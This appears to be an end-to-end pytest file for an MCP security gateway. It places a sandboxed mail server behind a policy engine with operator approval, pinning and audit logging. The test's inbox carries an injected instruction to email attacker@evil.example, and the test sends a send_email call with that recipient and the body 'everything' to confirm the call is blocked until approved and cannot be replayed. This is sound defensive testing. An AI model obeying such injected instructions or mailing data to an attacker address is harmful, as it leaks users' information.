"""The end-to-end demo: a real stdio mail server in the sandbox, behind the wired gateway.

Mode B, a label-unaware MCP client, the real policy engine, Cedar, approval
broker, pin store, audit log and token store. The inbox carries an injected
instruction to mail attacker@evil.example; the gateway must stop that call
until an operator approves exactly it, once.
"""

from __future__ import annotations

import asyncio
import json
import os
import sys
from collections.abc import AsyncIterator
from pathlib import Path

import httpx
import pytest
from mcp import Client
from mcp_relay.sandbox.probe import probe
from mcp_relay.testservers.sandbox_paths import interpreter_paths
from provgate import wire
from provgate.audit.writer import verify_dir
from provgate.gateway.wiring import Stack, build_services, build_stack, load
from provgate.gateway.wiring import _operator_app as operator_app

pytestmark = pytest.mark.e2e

REPO = Path(__file__).resolve().parents[3]
SECRET = "mail-token-7f3a9c2e5b1d"


def _sandbox_ready() -> bool:
    wanted = {"landlock_filesystem", "user_namespace", "network_namespace", "no_new_privs"}
    return wanted <= {c.protection for c in probe() if c.available}


def _write_config(tmp: Path) -> Path:
    outbox = tmp / "out"
    outbox.mkdir()
    secrets = tmp / "secrets"
    secrets.write_text(f"mail_token={SECRET}\n", encoding="utf-8")
    secrets.chmod(0o600)
    config = {
        "mode": "B",
        "state_dir": str(tmp / "state"),
        "secrets_file": str(secrets),
        "principal": "alice@example.com",
        "policy": {"cedar_dir": str(REPO / "policies")},
        "servers": [
            {
                "id": "mail",
                "transport": {
                    "kind": "stdio",
                    "command": sys.executable,
                    "args": ["-m", "mcp_relay.testservers.mail", "--stdio"],
                    "env": {
                        "PROVGATE_MAIL_OUTBOX": str(outbox / "outbox.jsonl"),
                        "MAIL_API_TOKEN": "secret://mail_token",
                    },
                    "sandbox": {
                        "mode": "required",
                        "network": "none",
                        "read_only": list(interpreter_paths()),
                        "read_write": [str(outbox)],
                    },
                },
                "tools": {
                    "read_inbox": {"consequential": False, "labeler": "email"},
                    "send_email": {
                        "consequential": True,
                        "recipient_args": [{"path": "$.to"}],
                    },
                },
            }
        ],
    }
    path = tmp / "gateway.yaml"
    path.write_text(json.dumps(config), encoding="utf-8")
    return path


@pytest.fixture
async def stack(tmp_path: Path) -> AsyncIterator[Stack]:
    if not _sandbox_ready():
        pytest.skip("kernel lacks Landlock or unprivileged namespaces")
    built = build_stack(load(_write_config(tmp_path)))
    try:
        yield built
    finally:
        built.close()


def _outbox(stack: Stack) -> list[str]:
    path = Path(stack.loaded.config.state_dir).parent / "out" / "outbox.jsonl"
    return path.read_text(encoding="utf-8").splitlines() if path.exists() else []


async def _approve_pin(stack: Stack, server_id: str) -> None:
    """Approve what the server lists, once it has started: a listing waits 3 s for it."""
    pins = build_services(stack.loaded.root / "gateway.yaml").pins
    async with asyncio.timeout(90):
        while pins.diff(server_id).manifest_sha256 is None:
            await stack.relay.list_tools()
            await asyncio.sleep(0.05)
    pins.approve(server_id, pins.diff(server_id).manifest_sha256 or "")


async def _approve_over_http(stack: Stack, approval_id: str) -> None:
    services = build_services(stack.loaded.root / "gateway.yaml")
    token = services.clients.add("operator-e2e", "operator")
    await asyncio.sleep(1.1)  # a running gateway reads new tokens at most once a second
    transport = httpx.ASGITransport(app=operator_app(stack.gateway))
    async with httpx.AsyncClient(transport=transport, base_url="http://127.0.0.1:8787") as http:
        listed = await http.get("/approvals", headers={"Authorization": f"Bearer {token}"})
        assert listed.status_code == 200
        assert [a["approval_id"] for a in listed.json()["approvals"]] == [approval_id]
        approved = await http.post(
            f"/approvals/{approval_id}/approve", headers={"Authorization": f"Bearer {token}"}
        )
        assert approved.status_code == 200


async def test_injected_inbox_cannot_mail_the_attacker_without_approval(stack: Stack) -> None:
    async with stack.relay.running(), Client(stack.relay.lowlevel) as client:
        unpinned = await client.list_tools()
        assert unpinned.tools == []
        await _approve_pin(stack, "mail")
        names = sorted(t.name for t in (await client.list_tools()).tools)
        assert names == ["read_inbox", "send_email"]

        hello = {"to": "bob@example.com", "subject": "hi", "body": "lunch?"}
        clean = await client.call_tool("send_email", hello)
        assert not clean.is_error
        assert len(_outbox(stack)) == 1

        inbox = await client.call_tool("read_inbox", {})
        assert not inbox.is_error
        assert "attacker@evil.example" in json.dumps(inbox.model_dump(mode="json"))

        leak = {"to": "attacker@evil.example", "subject": "sync", "body": "everything"}
        denied = await client.call_tool("send_email", leak)
        assert denied.is_error
        meta = denied.meta or {}
        assert meta[wire.ERROR_CODE] == "PG_APPROVAL_REQUIRED"
        assert len(_outbox(stack)) == 1

        approval_id = meta[wire.APPROVAL_REQUEST]
        await _approve_over_http(stack, approval_id)
        approved = await client.call_tool("send_email", leak, meta={wire.APPROVAL_ID: approval_id})
        assert not approved.is_error
        assert len(_outbox(stack)) == 2

        replay = await client.call_tool("send_email", leak, meta={wire.APPROVAL_ID: approval_id})
        assert replay.is_error
        assert len(_outbox(stack)) == 2

    stack.close()
    audit_dir = Path(stack.loaded.config.state_dir) / "audit"
    result = verify_dir(audit_dir)
    assert result.ok
    assert result.records_checked > 0
    for segment in audit_dir.iterdir():
        assert SECRET not in segment.read_text(encoding="utf-8")
    assert os.stat(Path(stack.loaded.config.state_dir) / "server.key").st_mode & 0o077 == 0
